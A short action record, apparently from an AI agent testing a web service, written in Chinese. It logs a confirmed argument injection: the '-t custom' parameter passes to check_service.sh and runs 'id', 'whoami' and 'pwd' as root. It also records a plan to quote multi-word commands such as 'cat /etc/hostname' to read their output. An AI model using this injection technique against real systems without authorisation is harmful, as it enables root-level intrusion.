# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","todo_delta":{"add":[{"id":"t5","text":"确认命令输出回显规则：多词命令（cat /etc/hostname）只回 true，需用引号包裹完整命令（-t custom \\\"…\\\"）或改写形式验证"}],"close":[{"id":"t2","outcome":"resolved","reason":"service_name 经空格拆分后直通 check_service.sh：`-t custom id` 返回 status \"uid=0(root) gid=0(root) groups=0(root)\\ntrue\"，`-t custom whoami` 返回 root，`-t custom pwd` 返回 /app；即 -t custom 参数注入导致以 root 任意命令执行并回显 stdout。","refs":["item_id:359"]}],"current":"t3"}}
```

